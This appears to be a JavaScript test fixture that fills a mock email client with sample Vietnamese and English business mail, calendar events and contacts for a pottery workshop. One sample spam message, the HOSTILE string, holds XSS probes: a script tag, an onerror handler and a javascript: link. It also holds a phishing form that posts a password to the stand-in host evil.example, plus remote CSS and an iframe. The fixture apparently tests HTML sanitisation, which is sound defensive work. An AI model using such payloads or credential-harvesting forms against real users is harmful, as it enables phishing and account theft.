import { newId } from './http.mjs';
import { MockMailbox } from './mailbox.mjs';

const MINUTE = 60_000;
const DAY = 1440;

const LAN = { name: 'Trần Thị Lan', address: 'lan@gommoc.example' };
const SUPPORT = { name: 'Gốm Mộc Support', address: 'support@gommoc.example' };
const MINH = { name: 'Nguyễn Hoàng Minh', address: 'minh.nguyen@thienthanh.example' };
const HUONG = { name: 'Phạm Thu Hương', address: 'huong@studiomua.example' };
const DAVID = { name: 'David Okafor', address: 'david@harbourhome.example' };
const SOPHIE = { name: 'Sophie Laurent', address: 'sophie@atelier-lyon.example' };
const YUKI = { name: 'Yuki Tanaka', address: 'yuki.tanaka@example.jp' };
const BANK = { name: 'Ngân hàng An Phú', address: 'thongbao@anphubank.example' };
const COURIER = { name: 'Giao Nhanh 24', address: 'no-reply@giaonhanh24.example' };
const PRINTER = { name: 'Xưởng in Bảo Tín', address: 'ketoan@baotin.example' };

const paragraphs = (...lines) => lines.map((line) => `<p>${line}</p>`).join('');
const file = (fileName, contentType, size) => ({
  fileName,
  contentType,
  isInline: false,
  contentId: null,
  content: Buffer.alloc(size, 32),
});
const passed = (address) => ({
  spf: 'pass',
  dkim: 'pass',
  dkimDomain: address.split('@')[1],
  dmarc: 'pass',
  arc: 'none',
});

const PHOTO = Buffer.from(
  'iVBORw0KGgoAAAANSUhEUgAAAPAAAACMBAMAAACwmzkbAAAAGFBMVEXe1cfa0sXZ0sXY0sXJwbG5q5Wyq5xNboyDT4rtAAADVElEQVR42u2bT28SQRTA' +
  '31uI4gGYRRMvtKD1KIGUg0ebmOrNQ+PRHkxMvRu/hJ+jNz+DPfVkE2KhVBMTKYmeNIUFPGAiOx74T4cxM8wbiAynnd0sv31/5s17b2fxLizn54EDO7AD' +
  'O7ADrzo4qn8rMuCBdTAyuCwBbgM0rYL9yxJEi8COALf1yKi1Hvule48YAADw0tEWtwbGr6/YaMDfpQJbXh1/wCae4llZ5z8ivobAP/amnj2C3eXM46yt' +
  'AMI3TqeGh9Zs3Hk/OTrJWwuZPPd2PPhwHNiL1Z3CGHact7hITIWMYD2WxbpQeAvg7NIltg0eeVS4rNTHs3tfZxQ0e+uXZTK74NH07WVcQk8LDhdbIqxP' +
  'w8X/oLd2NmaLrha64I3hQdsqGBOjWB2W9UKXTiUBGD87iA2Ot6In2a4tcKL6ciQmpiNaZB2wX3kTmximI19iVsB4fjANSv+80bXhXPEns+70WMPB1MH4' +
  'qXDl1H6LHozxF1dP3q4xcnDys4jxukzuXNeeC5//l6p/ecoWFp9/iMSqFlkYAOD6KS0Yq/O8aJ+RghNFAOBNQb5zq0wK5jsA0IKkwEuTlGCs9nPqlkDk' +
  'p4wQzG8CABcTFHWt1r1N7PYzWhE7QhlAfhcBoAUAMcG0VessKqkav8vS+AKdjbk/rNdQQI6WyWyc2JW1eTxCr2ayghgzVGD8Jr++yagk7oC0rZYlUzUa' +
  'bEqYLNqU3FoFHN8Zz+HkokJ4VhuYRKpGMjBb1a5Pjv1frQg8mxgIa5YCrarZWnb2cK0kDmyDee5fWq7TSoxzc+uA3sZsYZfz1K07v0iqBLQSszmBi86r' +
  '63Kdcipwuw/GFiSZ9HWB8fR2IHHSF2s6zJCVMIMHaIqdOiTLq4e69A2ENBUwvy+/XqaL1XKZKmSRC0/NvRFSArc/yq7+ydOpumduuYwqbXzLBZIZc7ip' +
  'go4q7WAL6wXJJE+lyMCyhY/vkbYUjWVEnqmEixODmxq6MALmpvbgeIY2+YTkeXVoKNn2zOxr4hbAQpEvbJQwdQMW1gKHRraV6eTVtdkTDVtl6oyAobUt' +
  'sGF9/oi2aAsvFuXq7qHntRSbY3DqzxUaDbwDjWAZ30nwGoD7JMWBHdiBHdiBHdiBHdiBVwn8F9ZPyY3gA4YlAAAAAElFTkSuQmCC',
  'base64',
);

const NEWSLETTER = `<html><head><style>
  .wrap{background:#0b3d4a;padding:24px} .card{background:#ffffff;color:#1b2a30;border-radius:8px;padding:24px}
  h1{font-family:Georgia,serif;font-size:26px}</style></head>
  <body bgcolor="#0b3d4a"><div class="wrap"><table class="card" width="640" align="center"><tr><td>
  <img src="https://images.example/header.png" width="592" height="160" alt="Kiln fair 2027">
  <h1>Kiln fair 2027: stands are open</h1>
  <p>Book before 15 January to keep last year’s price.</p>
  <p><a href="https://fair.example/stands">Choose a stand</a></p>
  <img src="https://track.example/o.gif" width="1" height="1" alt="">
  </td></tr></table></div></body></html>`;

const HOSTILE = `<p>Dear customer, your account is locked.</p>
  <script>window.top.document.title='hacked'</script>
  <img src=x onerror="window.top.document.title='hacked'">
  <form action="https://evil.example/collect"><input name="password"><button>Unlock</button></form>
  <a href="javascript:window.top.document.title='hacked'">Unlock now</a>
  <style>@import url(https://evil.example/x.css); body{background:url(https://evil.example/t.gif)}</style>
  <iframe src="https://evil.example"></iframe><p id="hostile-end">Thank you.</p>`;

const invited = (person, answer, isMe = false) => ({ ...person, answer, isOptional: false, isMe });

function catalogueCall(now) {
  const start = new Date(now + DAY * MINUTE);
  start.setUTCHours(3, 0, 0, 0);
  const end = new Date(start.getTime() + 30 * MINUTE);
  return {
    uid: 'catalogue-call@harbourhome.example',
    occurrence: null,
    summary: 'Spring catalogue call',
    description: 'We look at the order draft together.',
    location: 'Video call',
    url: null,
    start: start.toISOString(),
    end: end.toISOString(),
    timeZone: null,
    isAllDay: false,
    startsAt: start.toISOString(),
    endsAt: end.toISOString(),
    isFree: false,
    isPrivate: false,
    isCancelled: false,
    recurrence: null,
    isRepeating: false,
    reminders: [10],
    organizer: invited(DAVID, 'accepted'),
    attendees: [invited(DAVID, 'accepted'), invited(LAN, 'waiting', true)],
    isOrganizer: false,
    myAnswer: 'waiting',
  };
}

export function sampleEvents(now = Date.now()) {
  const own = { organizer: null, attendees: [], isOrganizer: true, myAnswer: null, description: null, url: null };
  const at = (days, hour, minutes) => {
    const start = new Date(now + days * DAY * MINUTE);
    start.setUTCHours(hour, 0, 0, 0);
    const end = new Date(start.getTime() + minutes * MINUTE);
    return { start: start.toISOString(), end: end.toISOString(), startsAt: start.toISOString(), endsAt: end.toISOString() };
  };
  const blank = {
    ...own, occurrence: null, location: null, timeZone: null, isAllDay: false, isFree: false, isPrivate: false, isCancelled: false,
    recurrence: null, isRepeating: false, reminders: [],
  };
  const day = (days) => {
    const { startsAt } = at(days, 0, 0);
    const until = at(days + 1, 0, 0).startsAt;
    return { start: startsAt.slice(0, 10), end: until.slice(0, 10), startsAt, endsAt: until };
  };
  return [
    { ...blank, ...at(-14, 2, 30), summary: 'Họp xưởng', location: 'Xưởng', recurrence: 'FREQ=WEEKLY', isRepeating: true, reminders: [10] },
    { ...blank, ...at(0, 7, 60), summary: 'Kiểm lò nung' },
    { ...blank, ...day(1), summary: 'Hội chợ gốm', isAllDay: true, isFree: true },
  ];
}

export function sampleSharedEvents(now = Date.now()) {
  const [, kiln] = sampleEvents(now);
  const at = (hour) => {
    const [start, end] = [hour, hour + 1].map((each) => {
      const time = new Date(now);
      time.setUTCHours(each, 0, 0, 0);
      return time.toISOString();
    });
    return { start, end, startsAt: start, endsAt: end };
  };
  return [
    { ...kiln, ...at(3), summary: 'Giao men mới', location: 'Kho' },
    { ...kiln, ...at(5), summary: 'Khám bệnh', isPrivate: true },
  ];
}

export function sampleHeld(address) {
  const held = (from, subject, reason, heldFor, to = address) => ({
    id: newId(), receivedAt: new Date(Date.now() - 90 * MINUTE).toISOString(), from, to, subject, size: 4_200, reason, heldFor,
  });
  return [
    [
      held('offers@shop.example', 'Weekly offers', 'company_rule', 'mailbox'),
      held('billing@unknown.example', 'Your invoice', 'dangerous_file', 'mailbox'),
    ],
    [held('mai@gommoc.example', 'Nghỉ Tết', 'moderation', 'group', 'xuong@gommoc.example')],
  ];
}

export function sampleContacts() {
  const blank = { givenName: null, familyName: null, nickname: null, title: null, addresses: [], birthday: null, url: null, note: null };
  const card = (person, organization, phones = []) => ({
    id: newId(), ...blank, owner: null, mayChange: true, name: person.name, organization, emails: [{ value: person.address, kind: 'work' }], phones,
  });
  return [
    card(MINH, 'Thiên Thanh', [{ value: '+84 912 345 678', kind: 'cell' }]),
    card(HUONG, 'Studio Mùa'),
    card(DAVID, 'Harbour Home'),
  ];
}

function fillPersonal(mailbox, now) {
  const ago = (minutes) => new Date(now - minutes * MINUTE);
  mailbox.addFolder('Nhà cung cấp');
  mailbox.addFolder('Đơn hàng');
  mailbox.signature = {
    html: '<div><b>Trần Thị Lan</b></div><div>Chủ xưởng · Gốm Mộc</div><div>12 Ngõ Gốm, Bát Tràng, Hà Nội</div>',
    onNewMail: true,
    onReplies: false,
  };

  mailbox.add({
    at: ago(12),
    from: COURIER,
    to: [LAN],
    subject: 'Đơn GN24-883120 đã giao thành công',
    text: 'Kiện hàng gửi tới Phạm Thu Hương (Đà Nẵng) đã được giao lúc 10:32.\nXem biên nhận tại https://giaonhanh24.example/bn/883120',
    isSeen: false,
    verdict: passed(COURIER.address),
  });

  const glaze = mailbox.add({
    folder: 'sent',
    kind: 'sent',
    at: ago(4 * DAY),
    from: LAN,
    to: [MINH],
    subject: 'Báo giá men gốm đợt tháng 12',
    html: paragraphs('Chào Minh,', 'Bên chị cần báo giá men lam và men ngọc cho 500 bộ ấm chén, giao trước Tết.'),
    delivery: { state: 'delivered', recipients: [{ address: MINH.address, state: 'delivered' }] },
  });
  mailbox.add({
    threadId: glaze.threadId,
    at: ago(29),
    from: MINH,
    to: [LAN],
    cc: [HUONG],
    subject: 'Re: Báo giá men gốm đợt tháng 12',
    html:
      paragraphs(
        'Chào chị Lan,',
        'Em gửi chị bảng báo giá đã cập nhật cho đợt tháng 12. So với lần trước, giá men lam giảm 4% khi đặt từ 500 bộ trở lên:',
      ) +
      '<ul><li>Men lam cổ: <strong>182.000 ₫/kg</strong></li><li>Men ngọc: <strong>165.000 ₫/kg</strong></li></ul>' +
      '<p><img src="https://thienthanh.example/bang-mau-men.png" width="360" height="120"></p>' +
      paragraphs('Chị xem giúp em và phản hồi trước thứ Sáu nhé.', 'Trân trọng,<br>Nguyễn Hoàng Minh') +
      '<blockquote type="cite">Chào Minh, bên chị cần báo giá men lam và men ngọc.</blockquote>',
    isFlagged: true,
    files: [
      file('Báo-giá-men-gốm-T12.pdf', 'application/pdf', 482_000),
      file('Bảng-màu-men-2026.xlsx', 'application/vnd.openxmlformats-officedocument.spreadsheetml.sheet', 96_000),
      file('mau-men-ngoc.jpg', 'image/jpeg', 1_120_000),
    ],
    verdict: passed(MINH.address),
  });

  mailbox.add({
    at: ago(55),
    from: DAVID,
    to: [LAN],
    subject: 'Wholesale order for the spring catalogue',
    html: paragraphs(
      'Hi Lan,',
      'We would like to place a first order of 120 celadon tea sets and 60 bud vases for our spring catalogue.',
      'Could you tell us your lead time and whether you can pack each set in its own box?',
      'Best regards,<br>David Okafor',
    ),
    isSeen: false,
    files: [file('Order-draft.pdf', 'application/pdf', 210_000)],
    verdict: passed(DAVID.address),
  });

  mailbox.add({
    at: ago(100),
    from: BANK,
    to: [LAN],
    subject: 'Thông báo biến động số dư tài khoản',
    text: 'Tài khoản 0481 •••• 2207 vừa nhận 18.400.000 ₫ từ CONG TY TNHH TRA VIET.\nNội dung: Thanh toan don hang GM-2291',
    verdict: passed(BANK.address),
  });

  const photos = mailbox.add({
    at: ago(3 * DAY),
    from: SOPHIE,
    to: [LAN],
    subject: 'Photos for the Lyon pop-up',
    html: paragraphs('Hello Lan, could you send a few photos of the new vases for the window?'),
  });
  mailbox.add({
    threadId: photos.threadId,
    folder: 'sent',
    kind: 'sent',
    at: ago(2 * DAY),
    from: LAN,
    to: [SOPHIE],
    subject: 'Re: Photos for the Lyon pop-up',
    html: paragraphs('Here they are. The blue one is my favourite.'),
    files: [file('vases.zip', 'application/zip', 2_400_000)],
    delivery: { state: 'delivered', recipients: [{ address: SOPHIE.address, state: 'delivered' }] },
  });
  mailbox.add({
    threadId: photos.threadId,
    at: ago(1.2 * DAY),
    from: SOPHIE,
    to: [LAN],
    subject: 'Re: Photos for the Lyon pop-up',
    html:
      paragraphs('These are lovely! Could we get the blue vase on a plain background too?') +
      '<p><img src="cid:window@atelier" alt="Shop window" width="240" height="140"></p>',
    files: [{ fileName: 'window.png', contentType: 'image/png', isInline: true, contentId: 'window@atelier', content: PHOTO }],
  });

  const shoot = mailbox.add({
    at: ago(2.1 * DAY),
    from: HUONG,
    to: [LAN],
    subject: 'Lịch chụp ảnh sản phẩm tuần sau',
    html: paragraphs('Chị Lan ơi, tuần sau chị rảnh hôm nào để chụp bộ men lam ạ?'),
  });
  mailbox.add({
    threadId: shoot.threadId,
    folder: 'sent',
    kind: 'sent',
    at: ago(1.6 * DAY),
    from: LAN,
    to: [HUONG],
    subject: 'Re: Lịch chụp ảnh sản phẩm tuần sau',
    html: paragraphs('Thứ Ba 9 giờ được không em?'),
    delivery: { state: 'delivered', recipients: [{ address: HUONG.address, state: 'delivered' }] },
  });
  mailbox.add({
    threadId: shoot.threadId,
    at: ago(1.3 * DAY),
    from: HUONG,
    to: [LAN],
    subject: 'Re: Lịch chụp ảnh sản phẩm tuần sau',
    html: paragraphs('Dạ thứ Ba 9 giờ được chị ạ, em sẽ mang thêm phông nền gỗ.'),
  });

  const osaka = mailbox.add({
    at: ago(1.4 * DAY),
    from: YUKI,
    to: [LAN],
    subject: 'Question about shipping to Osaka',
    html: paragraphs('Hello, I found your shop through a friend. Do you ship to Japan, and how much would two tea bowls cost?'),
  });
  const answer = mailbox.add({
    folder: 'drafts',
    kind: 'draft',
    threadId: osaka.threadId,
    at: ago(23),
    from: LAN,
    to: [YUKI],
    subject: 'Re: Question about shipping to Osaka',
    html: paragraphs(
      'Hello Yuki,',
      'Thank you for writing. Yes, we ship to Japan: two tea bowls weigh about 1.2 kg packed, and delivery to Osaka takes 5 to 7 working days.',
      'Kind regards,<br>Lan',
    ),
    isDraft: true,
    draft: { to: [YUKI.address], cc: [], bcc: [], original: { id: osaka.id, action: 'reply' } },
  });
  mailbox.approvals.push({
    id: newId(),
    draftId: answer.id,
    requestedAt: answer.receivedAt,
    connection: { id: 'assistant', name: 'Mộc Assistant' },
  });

  mailbox.add({
    at: ago(4.2 * DAY),
    from: PRINTER,
    to: [LAN],
    subject: 'Hóa đơn in hộp quà Tết',
    text: 'Kính gửi Quý khách,\n\nXưởng in Bảo Tín gửi hóa đơn cho đơn in hộp quà Tết.\n\nTrân trọng',
    files: [file('HD-0231.pdf', 'application/pdf', 88_000)],
  });
  mailbox.add({
    at: ago(5 * DAY),
    from: { name: 'Kiln Fair', address: 'news@fair.example' },
    to: [LAN],
    subject: 'Kiln fair 2027: stands are open',
    html: NEWSLETTER,
    verdict: passed('news@fair.example'),
    isExternal: true,
    unsubscribe: { isOneClick: true, mailto: null, page: 'https://fair.example/leave' },
  });
  mailbox.add({
    at: ago(5.2 * DAY),
    from: DAVID,
    to: [LAN],
    subject: 'Invitation: Spring catalogue call',
    text: 'Let us go through the order together.',
    isExternal: true,
    receiptAskedBy: DAVID.address,
    verdict: passed(DAVID.address),
    invitation: { event: catalogueCall(now), myAnswer: 'waiting' },
  });
  mailbox.add({
    folder: 'Nhà cung cấp',
    at: ago(9 * DAY),
    from: MINH,
    to: [LAN],
    subject: 'Lịch giao đất sét tháng 11',
    text: 'Chị Lan ơi, xe đất sét sẽ tới xưởng sáng thứ Tư.',
  });
  mailbox.add({
    folder: 'spam',
    at: ago(2.5 * DAY),
    from: { name: 'Account Security', address: 'security@anphubank.example' },
    to: [LAN],
    subject: 'Your account is locked',
    html: HOSTILE,
    isSeen: false,
    verdict: { spf: 'fail', dkim: 'none', dmarc: 'fail', arc: 'none', spamScore: 14.2, spamRequiredScore: 6, spamReason: 'dmarc' },
  });
  mailbox.add({
    folder: 'sent',
    kind: 'sent',
    at: ago(6 * DAY),
    from: LAN,
    to: [{ address: 'khoa.tran@oldshop.example' }],
    subject: 'Catalogue 2027',
    html: paragraphs('Gửi anh Khoa bản catalogue mới.'),
    delivery: {
      state: 'failed',
      recipients: [{ address: 'khoa.tran@oldshop.example', state: 'failed', code: 550, status: '5.1.1', reason: 'No such user here' }],
    },
  });
  for (let number = 0; number < 70; number += 1) {
    mailbox.add({
      at: ago(10 * DAY + number * 310),
      from: number % 3 ? DAVID : HUONG,
      to: [LAN],
      subject: number % 3 ? `Order update ${200 - number}` : `Ảnh sản phẩm đợt ${70 - number}`,
      html: paragraphs(number % 3 ? 'Everything is on schedule for this week.' : 'Em gửi chị ảnh đã chỉnh màu.'),
      files: number % 7 ? [] : [file('photo.jpg', 'image/jpeg', 340_000)],
    });
  }
}

function fillSupport(mailbox, now) {
  const ago = (minutes) => new Date(now - minutes * MINUTE);
  const questions = [
    ['Vũ Ngọc Ánh', 'anh.vu@example.vn', 'Đơn GM-2291 bao giờ giao ạ?', 'Shop ơi cho em hỏi đơn GM-2291 đã gửi chưa ạ?'],
    ['Emma Novak', 'emma@example.cz', 'Broken saucer in my parcel', 'Hello, one of the saucers arrived broken. Can I get another one?'],
    ['Lê Quốc Bảo', 'bao.le@example.vn', 'Đổi mẫu men lam sang men ngọc', 'Em muốn đổi màu cho bộ ấm chén vừa đặt.'],
    ['Carlos Ruiz', 'carlos@example.es', 'Invoice for order GM-2274', 'Could you send the invoice with our VAT number?'],
    ['Đỗ Mai', 'mai.do@example.vn', 'Cảm ơn shop', 'Bộ ấm chén rất đẹp, cảm ơn shop nhiều.'],
  ];
  questions.forEach(([name, address, subject, text], index) => {
    mailbox.add({ at: ago(35 + index * 190), from: { name, address }, to: [SUPPORT], subject, text, isSeen: index > 3 });
  });
}

export function sampleMailboxes(onChange, now = Date.now()) {
  const personal = new MockMailbox({ address: LAN.address, displayName: LAN.name }, onChange);
  const support = new MockMailbox({ address: SUPPORT.address, displayName: SUPPORT.name, permission: 'send', isShared: true }, onChange);
  const orders = new MockMailbox(
    { address: 'donhang@gommoc.example', displayName: 'Orders', permission: 'read', isShared: true },
    onChange,
  );
  fillPersonal(personal, now);
  fillSupport(support, now);
  orders.add({ from: DAVID, to: [{ address: orders.address }], subject: 'Order GM-2290', text: 'Please confirm the delivery date.', at: new Date(now - 3 * DAY * MINUTE) });
  return [personal, support, orders];
}
